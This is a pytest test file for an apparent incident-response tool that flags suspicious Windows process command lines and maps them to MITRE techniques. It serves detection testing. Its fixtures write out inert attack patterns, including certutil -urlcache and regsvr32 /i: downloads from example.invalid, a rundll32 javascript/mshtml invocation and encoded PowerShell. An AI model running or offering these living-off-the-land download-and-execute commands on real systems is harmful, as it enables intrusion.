"""Contract tests for deterministic process findings over inert evidence."""

import base64
from dataclasses import FrozenInstanceError
from datetime import UTC, datetime
from uuid import UUID, uuid5

import pytest

from irsnapshot.analyzers.process_tree import build_process_tree
from irsnapshot.models import (
    EvidenceItem,
    KnownPath,
    PathContext,
    ProcessArtifact,
    SystemSnapshot,
)
from irsnapshot.severity import Severity


def _snapshot(snapshot_data, processes, *, known_paths=()) -> SystemSnapshot:
    data = dict(snapshot_data)
    data["processes"] = [item.model_dump(mode="json") for item in processes]
    data["path_context"] = PathContext(known_paths=list(known_paths)).model_dump(
        mode="json"
    )
    for run in data["collector_runs"]:
        if run["collector"] == "processes":
            run["item_count"] = len(processes)
    return SystemSnapshot.model_validate(data)


def _context(snapshot):
    from irsnapshot.rules.base import AnalysisContext

    return AnalysisContext(
        snapshot=snapshot,
        tree=build_process_tree(snapshot.processes),
        network_links=[],
    )


def _rule(rule_id):
    from irsnapshot.rules.process_rules import PROCESS_RULES

    return next(rule for rule in PROCESS_RULES if rule.rule_id == rule_id)


def _evaluate(rule_id, snapshot):
    return _rule(rule_id).evaluate(_context(snapshot))


def _process(process_factory, pid, executable, arguments=None, **kwargs):
    return process_factory(
        pid,
        name=kwargs.pop("name", executable.rsplit("\\", 1)[-1]),
        executable=executable,
        command_line=arguments,
        username=kwargs.pop("username", r"EXAMPLE\Ana"),
        **kwargs,
    )


def _known(kind, path):
    return KnownPath(kind=kind, path=path, source="synthetic fixture")


def test_rule_base_preserves_metadata_evidence_and_deterministic_identity(
    snapshot_data, process_factory
):
    from irsnapshot.rules.base import Rule, finding_id, make_finding

    one = _process(
        process_factory,
        11,
        r"C:\Tools\one.exe",
        [r"C:\Tools\one.exe"],
    )
    two = _process(
        process_factory,
        12,
        r"C:\Tools\two.exe",
        [r"C:\Tools\two.exe"],
    )
    context = _context(_snapshot(snapshot_data, [two, one]))
    evidence = [
        EvidenceItem(
            artifact_id=two.artifact_id,
            field="executable",
            value=two.executable,
            explanation="Raw executable path.",
        ),
        EvidenceItem(
            artifact_id=one.artifact_id,
            field="pid",
            value=one.pid,
            explanation="Raw process identifier.",
        ),
    ]

    rule = None

    def evaluator(received):
        return [
            make_finding(
                received,
                rule,
                artifact_ids=[two.artifact_id, one.artifact_id, two.artifact_id],
                pids=[12, 11, 12],
                evidence=evidence,
                description="Synthetic review condition; a benign test fixture is expected.",
            )
        ]

    rule = Rule(
        rule_id="IRS-TEST",
        title="Synthetic review",
        severity=Severity.HIGH,
        evaluator=evaluator,
        mitre_technique="T0000",
        next_steps=("Check the first record.", "Check the second record."),
    )
    finding = rule.evaluate(context)[0]
    expected_id = uuid5(
        context.snapshot.snapshot_id,
        f"IRS-TEST|{one.artifact_id},{two.artifact_id}",
    )

    assert finding.finding_id == expected_id
    assert finding_id(
        context.snapshot.snapshot_id,
        "IRS-TEST",
        [two.artifact_id, one.artifact_id, two.artifact_id],
    ) == expected_id
    assert finding.rule_id == rule.rule_id
    assert finding.title == rule.title
    assert finding.severity == Severity.HIGH
    assert finding.mitre_technique == "T0000"
    assert finding.next_steps == ["Check the first record.", "Check the second record."]
    assert finding.artifact_ids == [one.artifact_id, two.artifact_id]
    assert finding.pids == [11, 12]
    assert finding.evidence == evidence
    with pytest.raises(FrozenInstanceError):
        rule.title = "changed"
    with pytest.raises(FrozenInstanceError):
        context.tree = build_process_tree([])


def test_process_rule_catalog_has_fixed_order_ids_and_severities():
    from irsnapshot.rules.process_rules import PROCESS_RULES

    assert [(rule.rule_id, rule.severity) for rule in PROCESS_RULES] == [
        ("IRS-P001", Severity.MEDIUM),
        ("IRS-P002", Severity.LOW),
        ("IRS-P003", Severity.HIGH),
        ("IRS-P004", Severity.MEDIUM),
        ("IRS-P005", Severity.HIGH),
        ("IRS-P006", Severity.MEDIUM),
        ("IRS-P007", Severity.LOW),
        ("IRS-P008", Severity.MEDIUM),
        ("IRS-P009", Severity.HIGH),
        ("IRS-P010", Severity.HIGH),
    ]


@pytest.mark.parametrize("host,option", [("powershell.exe", "-enc"), ("pwsh.exe", "-e")])
def test_p001_matches_only_parsed_encoded_command_host_options(
    snapshot_data, process_factory, host, option
):
    process = _process(process_factory, 21, host, [host, option, "opaque-data"])
    findings = _evaluate("IRS-P001", _snapshot(snapshot_data, [process]))

    assert len(findings) == 1
    assert findings[0].artifact_ids == [process.artifact_id]
    assert findings[0].pids == [21]
    assert {item.field for item in findings[0].evidence} >= {
        "executable",
        "command_line",
        "host_option",
    }
    assert "legitimate" in findings[0].description.casefold()


@pytest.mark.parametrize(
    "arguments",
    [
        ["powershell.exe", "-EncodedArguments", "opaque-data"],
        ["powershell.exe", "-Command", "Write-Output", "-enc", "data"],
        ["powershell.exe", "-enc:opaque-data"],
        ["powershell.exe", "-unknown", "-enc", "data"],
    ],
)
def test_p001_rejects_encoded_arguments_payload_and_unsupported_boundaries(
    snapshot_data, process_factory, arguments
):
    process = _process(process_factory, 22, "powershell.exe", arguments)
    assert _evaluate("IRS-P001", _snapshot(snapshot_data, [process])) == []


def test_p001_rejects_inconsistent_executable_identity(snapshot_data, process_factory):
    process = _process(
        process_factory,
        23,
        r"C:\Windows\System32\cmd.exe",
        ["powershell.exe", "-enc", "data"],
        name="powershell.exe",
    )
    assert _evaluate("IRS-P001", _snapshot(snapshot_data, [process])) == []


@pytest.mark.parametrize("option", ["-WindowStyle", "-window", "-w"])
def test_p002_matches_hidden_window_style_and_retains_value(
    snapshot_data, process_factory, option
):
    process = _process(
        process_factory,
        24,
        "pwsh.exe",
        ["pwsh.exe", option, "Hidden", "-NoProfile"],
    )
    finding = _evaluate("IRS-P002", _snapshot(snapshot_data, [process]))[0]

    option_evidence = next(
        item for item in finding.evidence if item.field == "host_option"
    )
    assert option_evidence.value == [option, "Hidden"]
    assert finding.severity == Severity.LOW


@pytest.mark.parametrize(
    "arguments",
    [
        ["powershell.exe", "-WindowStyle", "Normal"],
        ["powershell.exe", "-Command", "echo", "-WindowStyle", "Hidden"],
        ["powershell.exe", "-w"],
        ["powershell.exe", "-windowstylex", "Hidden"],
    ],
)
def test_p002_rejects_nonhidden_payload_missing_and_prefix_traps(
    snapshot_data, process_factory, arguments
):
    process = _process(process_factory, 25, "powershell.exe", arguments)
    assert _evaluate("IRS-P002", _snapshot(snapshot_data, [process])) == []


@pytest.mark.parametrize(
    "rule_id,child_name,severity",
    [
        ("IRS-P003", "powershell.exe", Severity.HIGH),
        ("IRS-P004", "cmd.exe", Severity.MEDIUM),
        ("IRS-P005", "wscript.exe", Severity.HIGH),
        ("IRS-P005", "cscript.exe", Severity.HIGH),
    ],
)
def test_office_direct_child_rules_require_a_verified_direct_link(
    snapshot_data, process_factory, rule_id, child_name, severity
):
    parent = _process(process_factory, 30, r"C:\Office\WINWORD.EXE", ["WINWORD.EXE"])
    child = _process(
        process_factory,
        31,
        rf"C:\Windows\System32\{child_name}",
        [child_name],
        ppid=30,
        created_at=datetime(2026, 9, 17, 14, 1, tzinfo=UTC),
    )
    finding = _evaluate(rule_id, _snapshot(snapshot_data, [child, parent]))[0]

    assert finding.severity == severity
    assert finding.artifact_ids == [parent.artifact_id, child.artifact_id]
    assert finding.pids == [30, 31]
    assert {item.field for item in finding.evidence} >= {
        "parent.executable",
        "parent.created_at",
        "child.executable",
        "child.created_at",
        "relationship",
    }
    assert "publisher" in finding.description.casefold()


@pytest.mark.parametrize("arguments", [["cmd.exe", "/c", "echo example"], None])
def test_office_child_findings_show_the_command_line_or_say_it_is_missing(
    snapshot_data, process_factory, arguments
):
    parent = _process(process_factory, 30, r"C:\Office\WINWORD.EXE", ["WINWORD.EXE"])
    child = _process(
        process_factory,
        31,
        r"C:\Windows\System32\cmd.exe",
        arguments,
        ppid=30,
        created_at=datetime(2026, 9, 17, 14, 1, tzinfo=UTC),
    )
    finding = _evaluate("IRS-P004", _snapshot(snapshot_data, [child, parent]))[0]

    item = next(item for item in finding.evidence if item.field == "child.command_line")
    assert (item.artifact_id, item.value) == (child.artifact_id, arguments)
    assert ("not available" in item.explanation) is (arguments is None)


@pytest.mark.parametrize(
    "office",
    [
        "WINWORD.EXE",
        "EXCEL.EXE",
        "POWERPNT.EXE",
        "OUTLOOK.EXE",
        "MSACCESS.EXE",
        "MSPUB.EXE",
        "ONENOTE.EXE",
    ],
)
def test_p003_accepts_the_fixed_office_basename_set(snapshot_data, process_factory, office):
    parent = _process(process_factory, 32, rf"C:\Office\{office}", [office])
    child = _process(
        process_factory,
        33,
        "powershell.exe",
        ["powershell.exe"],
        ppid=32,
        created_at=datetime(2026, 9, 17, 14, 1, tzinfo=UTC),
    )
    assert len(_evaluate("IRS-P003", _snapshot(snapshot_data, [parent, child]))) == 1


@pytest.mark.parametrize("uncertain", ["parent_time", "child_time", "newer_parent"])
def test_office_child_rules_reject_unknown_or_inconsistent_time_links(
    snapshot_data, process_factory, uncertain
):
    parent_time = datetime(2026, 9, 17, 14, tzinfo=UTC)
    child_time = datetime(2026, 9, 17, 14, 1, tzinfo=UTC)
    if uncertain == "parent_time":
        parent_time = None
    elif uncertain == "child_time":
        child_time = None
    elif uncertain == "newer_parent":
        parent_time = datetime(2026, 9, 17, 14, 2, tzinfo=UTC)
    parent = _process(
        process_factory, 34, "WINWORD.EXE", ["WINWORD.EXE"], created_at=parent_time
    )
    child = _process(
        process_factory,
        35,
        "powershell.exe",
        ["powershell.exe"],
        ppid=34,
        created_at=child_time,
    )

    assert _evaluate("IRS-P003", _snapshot(snapshot_data, [parent, child])) == []


def test_office_ancestor_and_inconsistent_parent_identity_do_not_match(
    snapshot_data, process_factory
):
    office = _process(process_factory, 36, "WINWORD.EXE", ["WINWORD.EXE"])
    intermediary = _process(
        process_factory, 37, "helper.exe", ["helper.exe"], ppid=36
    )
    shell = _process(
        process_factory, 38, "powershell.exe", ["powershell.exe"], ppid=37
    )
    disguised = _process(
        process_factory,
        39,
        r"C:\Office\notepad.exe",
        ["notepad.exe"],
        name="WINWORD.EXE",
    )
    other_shell = _process(
        process_factory, 40, "powershell.exe", ["powershell.exe"], ppid=39
    )

    snapshot = _snapshot(snapshot_data, [office, intermediary, shell, disguised, other_shell])
    assert _evaluate("IRS-P003", snapshot) == []


def test_p006_matches_only_an_executable_in_identified_temp(
    snapshot_data, process_factory
):
    process = _process(
        process_factory,
        41,
        r"C:\Users\Ana\AppData\Local\Temp\drop.exe",
        [r"C:\Users\Ana\AppData\Local\Temp\drop.exe"],
    )
    snapshot = _snapshot(
        snapshot_data,
        [process],
        known_paths=[_known("temp", r"C:\Users\Ana\AppData\Local\Temp")],
    )
    finding = _evaluate("IRS-P006", snapshot)[0]

    assert next(item for item in finding.evidence if item.field == "executable").value == process.executable
    assert "The path is inside the TEMP folder." in next(
        item for item in finding.evidence if item.field == "path_basis"
    ).value
    assert "installer" in finding.description.casefold()


def test_p006_does_not_infer_an_executable_from_command_text_or_path_prefix(
    snapshot_data, process_factory
):
    missing = process_factory(
        42,
        name="drop.exe",
        command_line=[r"C:\Users\Ana\AppData\Local\Temp\drop.exe"],
    )
    prefix = _process(
        process_factory,
        43,
        r"C:\Users\Ana\AppData\Local\Tempest\safe.exe",
        [r"C:\Users\Ana\AppData\Local\Tempest\safe.exe"],
    )
    snapshot = _snapshot(
        snapshot_data,
        [missing, prefix],
        known_paths=[_known("temp", r"C:\Users\Ana\AppData\Local\Temp")],
    )
    assert _evaluate("IRS-P006", snapshot) == []


def test_p007_matches_appdata_but_not_temp_or_conventional_local_programs(
    snapshot_data, process_factory
):
    roaming = _process(
        process_factory,
        44,
        r"C:\Users\Ana\AppData\Roaming\drop.exe",
        [r"C:\Users\Ana\AppData\Roaming\drop.exe"],
    )
    nested_programs = _process(
        process_factory,
        45,
        r"C:\Users\Ana\AppData\Local\Other\Programs\tool.exe",
        [r"C:\Users\Ana\AppData\Local\Other\Programs\tool.exe"],
    )
    local_program = _process(
        process_factory,
        46,
        r"C:\Users\Ana\AppData\Local\Programs\Acme\app.exe",
        [r"C:\Users\Ana\AppData\Local\Programs\Acme\app.exe"],
    )
    temp = _process(
        process_factory,
        47,
        r"C:\Users\Ana\AppData\Local\Temp\installer.exe",
        [r"C:\Users\Ana\AppData\Local\Temp\installer.exe"],
    )
    paths = [
        _known("profile", r"C:\Users\Ana"),
        _known("local_appdata", r"C:\Users\Ana\AppData\Local"),
        _known("appdata", r"C:\Users\Ana\AppData\Roaming"),
        _known("temp", r"C:\Users\Ana\AppData\Local\Temp"),
    ]
    findings = _evaluate(
        "IRS-P007",
        _snapshot(snapshot_data, [local_program, temp, nested_programs, roaming], known_paths=paths),
    )

    assert [item.pids for item in findings] == [[44], [45]]
    assert all("per-user" in item.description.casefold() for item in findings)


def test_p007_requires_executable_path_evidence(snapshot_data, process_factory):
    process = process_factory(
        48,
        name="drop.exe",
        command_line=[r"C:\Users\Ana\AppData\Roaming\drop.exe"],
    )
    snapshot = _snapshot(
        snapshot_data,
        [process],
        known_paths=[_known("profile", r"C:\Users\Ana")],
    )
    assert _evaluate("IRS-P007", snapshot) == []


def test_p008_matches_certutil_urlcache_with_tokenized_http_source(
    snapshot_data, process_factory
):
    arguments = [
        "certutil.exe",
        "-urlcache",
        "-split",
        "-f",
        "https://example.invalid/inert.bin",
        r"C:\Temp\inert.bin",
    ]
    process = _process(process_factory, 50, "certutil.exe", arguments)
    finding = _evaluate("IRS-P008", _snapshot(snapshot_data, [process]))[0]

    assert next(item for item in finding.evidence if item.field == "command_line").value == arguments
    assert next(item for item in finding.evidence if item.field == "remote_source").value == arguments[4]
    assert "certificate" in finding.description.casefold()


@pytest.mark.parametrize(
    "arguments",
    [
        ["certutil.exe", "-urlcache", "file:///C:/local.cer"],
        ["certutil.exe", "-verify", "https://example.invalid/cert.cer"],
        ["certutil.exe", "-urlcache", "https://example.invalid/inert.bin"],
        [
            "certutil.exe",
            "-urlcache",
            "-f",
            "https://example.invalid/inert.bin",
            "delete",
        ],
        ["certutil.exe", "-urlcache", "source=https://example.invalid/inert.bin"],
        ["certutil.exe", "-urlcachex", "https://example.invalid/inert.bin"],
        ["certutil.exe", "-urlcache", r"C:\Temp\local.cer"],
    ],
)
def test_p008_rejects_inspection_url_free_embedded_and_prefix_traps(
    snapshot_data, process_factory, arguments
):
    process = _process(process_factory, 51, "certutil.exe", arguments)
    assert _evaluate("IRS-P008", _snapshot(snapshot_data, [process])) == []


def test_p009_matches_only_first_rundll32_argument_as_javascript_mshtml_pattern(
    snapshot_data, process_factory
):
    pattern = r'javascript:"\..\mshtml,RunHTMLApplication";/* inert synthetic marker */'
    process = _process(process_factory, 52, "rundll32.exe", ["rundll32.exe", pattern])
    finding = _evaluate("IRS-P009", _snapshot(snapshot_data, [process]))[0]

    assert next(item for item in finding.evidence if item.field == "script_pattern").value == pattern
    assert "normal dll" in finding.description.casefold()


@pytest.mark.parametrize(
    "arguments",
    [
        ["rundll32.exe", r"C:\Windows\System32\shell32.dll,Control_RunDLL"],
        [
            "rundll32.exe",
            r"C:\safe.dll,Export",
            r'javascript:"\..\mshtml,RunHTMLApplication"',
        ],
        ["rundll32.exe", r'javascript:"\..\mshtml,RunHTMLApplications"'],
        ["rundll32.exe", r"prefix-javascript:\..\mshtml,RunHTMLApplication"],
    ],
)
def test_p009_rejects_normal_later_data_and_prefix_variants(
    snapshot_data, process_factory, arguments
):
    process = _process(process_factory, 53, "rundll32.exe", arguments)
    assert _evaluate("IRS-P009", _snapshot(snapshot_data, [process])) == []


def test_p010_matches_remote_inline_i_value_with_scrobj_target(
    snapshot_data, process_factory
):
    arguments = [
        "regsvr32.exe",
        "/s",
        "/n",
        "/u",
        "/i:https://example.invalid/inert.sct",
        r"C:\Windows\System32\scrobj.dll",
    ]
    process = _process(process_factory, 54, "regsvr32.exe", arguments)
    finding = _evaluate("IRS-P010", _snapshot(snapshot_data, [process]))[0]

    assert next(item for item in finding.evidence if item.field == "remote_install_argument").value == arguments[4]
    assert next(item for item in finding.evidence if item.field == "scriptlet_target").value == arguments[5]
    assert "local component" in finding.description.casefold()


@pytest.mark.parametrize(
    "arguments",
    [
        ["regsvr32.exe", "/s", r"C:\Windows\System32\normal.dll"],
        ["regsvr32.exe", r"/i:C:\Temp\local.sct", "scrobj.dll"],
        ["regsvr32.exe", "/i:https://example.invalid/inert.sct", "normal.dll"],
        ["regsvr32.exe", "/i", "https://example.invalid/inert.sct", "scrobj.dll"],
        ["regsvr32.exe", "/ix:https://example.invalid/inert.sct", "scrobj.dll"],
        ["regsvr32.exe", "scrobj.dll", "note=https://example.invalid/inert.sct"],
    ],
)
def test_p010_rejects_local_missing_separate_prefix_and_unrelated_url_forms(
    snapshot_data, process_factory, arguments
):
    process = _process(process_factory, 55, "regsvr32.exe", arguments)
    assert _evaluate("IRS-P010", _snapshot(snapshot_data, [process])) == []


def test_rule_output_is_stable_when_process_and_path_metadata_are_reordered(
    snapshot_data, process_factory
):
    first = _process(
        process_factory,
        60,
        r"C:\Users\Ana\AppData\Roaming\one.exe",
        [r"C:\Users\Ana\AppData\Roaming\one.exe"],
    )
    second = _process(
        process_factory,
        61,
        r"C:\Users\Ana\AppData\Local\Other\two.exe",
        [r"C:\Users\Ana\AppData\Local\Other\two.exe"],
    )
    paths = [
        _known("profile", r"C:\Users\Ana"),
        _known("appdata", r"C:\Users\Ana\AppData\Roaming"),
        _known("local_appdata", r"C:\Users\Ana\AppData\Local"),
    ]
    forward = _evaluate(
        "IRS-P007", _snapshot(snapshot_data, [second, first], known_paths=paths)
    )
    reverse = _evaluate(
        "IRS-P007",
        _snapshot(snapshot_data, [first, second], known_paths=list(reversed(paths))),
    )

    assert forward == reverse
    assert [finding.artifact_ids for finding in forward] == [
        [first.artifact_id],
        [second.artifact_id],
    ]


@pytest.mark.parametrize(
    "pattern",
    [
        r'javascript:"..\mshtml,RunHTMLApplication ";document.write()',
        r'javascript:"\..\mshtml,RunHTMLApplication ";document.write()',
    ],
)
def test_p009_accepts_canonical_and_retained_leading_backslash_forms(
    snapshot_data, process_factory, pattern
):
    process = _process(process_factory, 70, "rundll32.exe", ["rundll32.exe", pattern])
    findings = _evaluate("IRS-P009", _snapshot(snapshot_data, [process]))
    assert len(findings) == 1
    assert findings[0].severity == Severity.HIGH
    assert next(item for item in findings[0].evidence if item.field == "script_pattern").value == pattern


@pytest.mark.parametrize(
    "arguments",
    [
        ["-urlcache", "-f", "-p", "https://secret.invalid/password", r"C:\Temp\local.cer"],
        ["-p", "https://secret.invalid/password", "-urlcache", "-f", r"C:\Temp\local.cer"],
        ["-urlcache", "-f", r"C:\Temp\local.cer", "https://example.invalid/not-the-source"],
        ["-urlcache", "-f", "-unknown", "https://example.invalid/option-value"],
        ["-urlcache", "-f", "https://example.invalid/source", "-p", "secret"],
        ["-urlcache", "-f", "https://example.invalid/source", "one.bin", "two.bin"],
        ["-urlcache", "-urlcache", "-f", "https://example.invalid/source"],
    ],
)
def test_p008_does_not_promote_unrelated_values_to_urlcache_source(
    snapshot_data, process_factory, arguments
):
    process = _process(process_factory, 71, "certutil.exe", ["certutil.exe", *arguments])
    assert _evaluate("IRS-P008", _snapshot(snapshot_data, [process])) == []


@pytest.mark.parametrize(
    "flags",
    [
        ["-urlcache", "-f"],
        ["-f", "-urlcache"],
        ["-split", "-f", "-urlcache"],
        ["-f", "-urlcache", "-split"],
        ["-URLCache", "-SPLIT", "-F"],
    ],
)
def test_p008_supports_explicit_no_value_flags_before_the_source(
    snapshot_data, process_factory, flags
):
    source = "https://example.invalid/inert.bin"
    argv = ["certutil.exe", *flags, source, r"C:\Temp\inert.bin"]
    process = _process(process_factory, 72, "certutil.exe", argv)
    findings = _evaluate("IRS-P008", _snapshot(snapshot_data, [process]))
    assert len(findings) == 1
    assert next(item for item in findings[0].evidence if item.field == "remote_source").value == source
    assert next(item for item in findings[0].evidence if item.field == "download_options").value == flags


@pytest.mark.parametrize("url", ["http://[", "https://[not-an-ip]/payload"])
@pytest.mark.parametrize("rule_id", ["IRS-P008", "IRS-P010"])
def test_command_rule_malformed_url_authority_is_nonmatch(
    snapshot_data, process_factory, url, rule_id
):
    if rule_id == "IRS-P008":
        name, argv = "certutil.exe", ["certutil.exe", "-urlcache", "-f", url, r"C:\Temp\out.bin"]
    else:
        name, argv = "regsvr32.exe", ["regsvr32.exe", f"/i:{url}", "scrobj.dll"]
    process = _process(process_factory, 73, name, argv)
    assert _evaluate(rule_id, _snapshot(snapshot_data, [process])) == []


RULE_GUIDANCE = {
    "IRS-P001": ("T1027.010 Command Obfuscation", (
        "Read the decoded command and note any URLs, files or accounts.",
        "Check the parent process and user.",
        "Ask the owner whether a management tool or script runs it.")),
    "IRS-P002": ("T1564.003 Hidden Window", (
        "Read the full command line, and the decoded text under IRS-P001 if present.",
        "Check what started it.",
        "Look for a matching scheduled task or logon script.")),
    "IRS-P003": ("T1059.001 PowerShell", (
        "Ask the user which document was open and where it came from.",
        "Read the PowerShell command line.",
        "Review its child processes and connections.")),
    "IRS-P004": ("T1059.003 Windows Command Shell", (
        "Ask which document or add-in was in use.",
        "Read the cmd command line.",
        "Review what cmd started.")),
    "IRS-P005": ("T1059 Command and Scripting Interpreter", (
        "Ask which document was open.",
        "Find the script path in the command line.",
        "Review the script as text without running it.")),
    "IRS-P006": (None, (
        "Check whether an install or update was running.",
        "Check the file's signature and creation time.",
        "Identify what started it.")),
    "IRS-P007": (None, (
        "Identify the application and whether the user installed it.",
        "Check the file's signature.",
        "Look for a startup entry pointing to it.")),
    "IRS-P008": ("T1105 Ingress Tool Transfer", (
        "Check the source address against approved sites without opening it.",
        "Locate the output file and record its hash.",
        "Identify who ran the command.")),
    "IRS-P009": ("T1218.011 Rundll32", (
        "Preserve the full command line.",
        "Check the parent process.",
        "Review connections and child processes.")),
    "IRS-P010": ("T1218.010 Regsvr32", (
        "Record the remote address without opening it.",
        "Check the parent process and user.",
        "Search proxy or DNS logs for it.")),
    "IRS-R001": ("T1547.001 Registry Run Keys / Startup Folder", (
        "Confirm the program with the account owner.",
        "Check the target's signature and creation time.",
        "Check whether it is running now.")),
    "IRS-R002": ("T1053.005 Scheduled Task", (
        "Review the task's author, triggers and account.",
        "Inspect the target file.",
        "Check task history for past runs.")),
    "IRS-R003": ("T1543.003 Windows Service", (
        "Identify the product that installed it.",
        "Check the file's signature and folder permissions.",
        "Review the service account and start type.")),
    "IRS-F001": (None, (
        "Take the PC off the network.",
        "Keep the file and do not open it.",
        "Check where the list came from.")),
    "IRS-D001": (None, (
        "Open Windows Security and review Protection history.",
        "If Defender is also set to allow this malware, undo that first, see IRS-D003. While it is allowed, a "
        "scan may not remove it.",
        "Run a full scan or a Microsoft Defender Offline scan.",
        "Check whether the listed files still exist. Do not open them.")),
    "IRS-D002": (None, (
        "Find out how it arrived, for example a download, an email or a USB drive.",
        "Check whether the same malware was detected more than once.",
        "Review the startup entries for anything it left behind.")),
    "IRS-D003": (None, (
        "Find out who allowed it and why. Event 5007 in the Defender event log shows when the setting changed. "
        "If there is no such event, check whether a policy sets it.",
        "If nobody meant to allow it, undo the setting and run a full scan.",
        "Check whether the malware is on this PC, even if the scan finds nothing. Do not open it.",
        "If only an ID is shown, look up its name in PowerShell with Get-MpThreatCatalog -ThreatID and that number.")),
}


def test_every_rule_has_its_documented_technique_and_next_steps():
    from irsnapshot.rules import DEFAULT_RULES

    assert {rule.rule_id: (rule.mitre_technique, rule.next_steps) for rule in DEFAULT_RULES} == RULE_GUIDANCE


def _encoded(text):
    return base64.b64encode(text.encode("utf-16-le")).decode("ascii")


def _decoded_items(snapshot_data, process_factory, values):
    """Return IRS-P001 decoded_command evidence in process order."""

    processes = [
        _process(process_factory, 100 + index, "powershell.exe", ["powershell.exe", "-enc", value])
        for index, value in enumerate(values)
    ]
    findings = _evaluate("IRS-P001", _snapshot(snapshot_data, processes))
    assert [finding.pids for finding in findings] == [[process.pid] for process in processes]
    for finding, value in zip(findings, values):
        option = next(item for item in finding.evidence if item.field == "host_option")
        assert option.value == ["-enc", value]
    return [
        item for finding in findings for item in finding.evidence if item.field == "decoded_command"
    ]


INVALID_NOTE = "Some bytes were not valid text"
APPEARANCE_NOTE = "may not read the way it looks"


@pytest.mark.parametrize("text", ["Get-Date", "Get-Date\r\n\tGet-Host"])
def test_p001_shows_plain_decoded_text_with_its_limits(snapshot_data, process_factory, text):
    item, = _decoded_items(snapshot_data, process_factory, [_encoded(text)])

    assert item.value == text
    assert item.explanation == (
        "Decoded from the captured command line. Not executed by IRSnapshot. "
        "This does not show that it ran, or that it is all that ran. "
        "May contain passwords; review before sharing."
    )


@pytest.mark.parametrize(
    "text",
    ["caf\u00e9", "Get\u200b-Date", "\u202eGet-Date", "\ufeffGet-Date", "Get-Date\x00", "\x1b[2J", "\x7f"],
)
def test_p001_notes_hidden_or_non_ascii_characters(snapshot_data, process_factory, text):
    item, = _decoded_items(snapshot_data, process_factory, [_encoded(text)])

    assert item.value == text
    assert APPEARANCE_NOTE in item.explanation
    assert INVALID_NOTE not in item.explanation


@pytest.mark.parametrize(
    "data,text,appearance",
    [(b"A\x00B", "A\ufffd", False), (b"\xe9\x00\x00\xd8", "\u00e9\ufffd", True)],
)
def test_p001_notes_invalid_bytes_and_combines_notes(
    snapshot_data, process_factory, data, text, appearance
):
    item, = _decoded_items(snapshot_data, process_factory, [base64.b64encode(data).decode("ascii")])

    assert item.value == text
    assert "Not executed by IRSnapshot." in item.explanation
    assert INVALID_NOTE in item.explanation
    assert (APPEARANCE_NOTE in item.explanation) is appearance


@pytest.mark.parametrize("value", ["opaque-data", "/NoProfile", "caf\u00e9", " "])
def test_p001_keeps_the_finding_when_the_value_is_not_encoded_text(
    snapshot_data, process_factory, value
):
    item, = _decoded_items(snapshot_data, process_factory, [value])

    assert item.value is None
    assert item.explanation == (
        "Not decoded: the value is not valid encoded text. "
        "The original value is in the command_line evidence."
    )


def test_p001_reports_an_encoded_value_that_starts_with_a_slash(snapshot_data, process_factory):
    value = _encoded("\u2fffx")
    assert value.startswith("/")
    item, = _decoded_items(snapshot_data, process_factory, [value])
    assert item.value == "\u2fffx"


def _sized(length):
    """Return a decodable value of exactly this many captured characters."""

    encoded = "QQBB" * (length // 4)
    return encoded + " " * (length - len(encoded))


@pytest.mark.parametrize("length,decoded", [(32_766, True), (32_767, True), (32_768, False)])
def test_p001_limits_the_length_of_one_value(snapshot_data, process_factory, length, decoded):
    from irsnapshot.rules.process_rules import MAX_ENCODED_VALUE_CHARACTERS

    assert MAX_ENCODED_VALUE_CHARACTERS == 32_767
    item, = _decoded_items(snapshot_data, process_factory, [_sized(length)])
    assert (item.value is not None) is decoded
    assert ("too long" in item.explanation) is not decoded


@pytest.mark.parametrize("last,decoded", [(16_989, True), (16_990, True), (16_991, False)])
def test_p001_limits_the_total_length_in_one_report(snapshot_data, process_factory, last, decoded):
    from irsnapshot.rules.process_rules import MAX_ENCODED_REPORT_CHARACTERS

    assert MAX_ENCODED_REPORT_CHARACTERS == 1_000_000 == 30 * 32_767 + 16_990
    items = _decoded_items(snapshot_data, process_factory, [_sized(32_767)] * 30 + [_sized(last)])
    assert all(item.value is not None for item in items[:30])
    assert (items[30].value is not None) is decoded
    assert ("report limit" in items[30].explanation) is not decoded


def test_p001_values_that_are_skipped_do_not_use_the_report_total(snapshot_data, process_factory):
    items = _decoded_items(
        snapshot_data,
        process_factory,
        # Too long, thirty full-size values, over the remaining total, then an exact fit.
        [_sized(40_000), *[_sized(32_767)] * 30, _sized(16_992), _sized(16_990), _encoded("A")],
    )

    assert "too long" in items[0].explanation
    assert all(item.value is not None for item in items[1:31])
    assert "report limit" in items[31].explanation
    assert items[32].value is not None
    assert "report limit" in items[33].explanation


def test_p001_report_total_is_applied_in_the_same_order_for_reordered_input(
    snapshot_data, process_factory
):
    from irsnapshot.analyzers.engine import analyze_snapshot

    processes = [
        _process(process_factory, 100 + index, "powershell.exe",
                 ["powershell.exe", "-enc", _sized(32_767)])
        for index in range(32)
    ]
    forward = analyze_snapshot(_snapshot(snapshot_data, processes))
    reverse = analyze_snapshot(_snapshot(snapshot_data, processes[::-1]))

    assert forward.findings == reverse.findings
    skipped = [
        finding.pids for finding in forward.findings for item in finding.evidence
        if item.field == "decoded_command" and item.value is None
    ]
    assert sorted(skipped) == [[130], [131]]


def test_one_undecodable_command_does_not_affect_the_others(snapshot_data, process_factory):
    from irsnapshot.analyzers.engine import analyze_snapshot

    processes = [
        _process(process_factory, pid, "powershell.exe", ["powershell.exe", "-enc", value])
        for pid, value in ((81, _encoded("Get-Date")), (82, "not*base64"), (83, _encoded("Get-Host")))
    ]
    result = analyze_snapshot(_snapshot(snapshot_data, processes))

    assert result.complete and result.issues == []
    decoded = {
        finding.pids[0]: item.value
        for finding in result.findings if finding.rule_id == "IRS-P001"
        for item in finding.evidence if item.field == "decoded_command"
    }
    assert decoded == {81: "Get-Date", 82: None, 83: "Get-Host"}


def test_decoded_text_appears_only_as_p001_evidence_and_triggers_no_rule(
    snapshot_data, process_factory, caplog
):
    from irsnapshot.analyzers.engine import analyze_snapshot

    text = "powershell.exe -enc QQA= # marker-8d1f"
    process = _process(
        process_factory, 84, "powershell.exe",
        ["powershell.exe", "-w", "Hidden", "-enc", _encoded(text)],
    )
    with caplog.at_level("DEBUG"):
        result = analyze_snapshot(_snapshot(snapshot_data, [process]))

    assert [finding.rule_id for finding in result.findings] == ["IRS-P001", "IRS-P002"]
    assert result.model_dump_json().count("marker-8d1f") == 1
    values = [(item.field, item.value) for item in result.findings[0].evidence]
    assert ("decoded_command", text) in values
    assert "decoded_command" not in {item.field for item in result.findings[1].evidence}
    assert "opaque" not in result.model_dump_json()
    assert "marker-8d1f" not in caplog.text
